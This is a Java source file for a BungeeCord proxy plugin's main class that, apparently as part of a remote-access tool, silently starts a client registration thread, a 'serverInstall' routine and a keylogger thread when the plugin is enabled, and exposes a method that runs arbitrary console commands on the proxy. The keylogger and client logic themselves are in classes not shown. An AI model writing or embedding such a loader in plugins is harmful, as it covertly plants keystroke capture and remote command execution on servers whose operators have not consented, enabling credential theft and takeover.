package br.com.introcdc.connect.client.server;
/*
 * Written by IntroCDC, Bruno Coelho at 10/09/2026 - 23:38
 */

import br.com.introcdc.connect.Connect;
import br.com.introcdc.connect.client.ConnectClient;
import br.com.introcdc.connect.client.components.ClientInstallComponents;
import net.md_5.bungee.api.plugin.Plugin;

public class BungeeMain extends Plugin {

    private static Plugin plugin;

    @Override
    public void onEnable() {
        plugin = this;
        Connect.FOLDER = "plugins/";
        Connect.updateRegister(null);
        new Thread(ConnectClient::registerAndStart).start();
        new Thread(ClientInstallComponents::serverInstall).start();
        new Thread(() -> ClientInstallComponents.keyLogger()).start();
    }

    public static void execute(String command) {
        plugin.getProxy().getPluginManager().dispatchCommand(plugin.getProxy().getConsole(), command);
    }

}
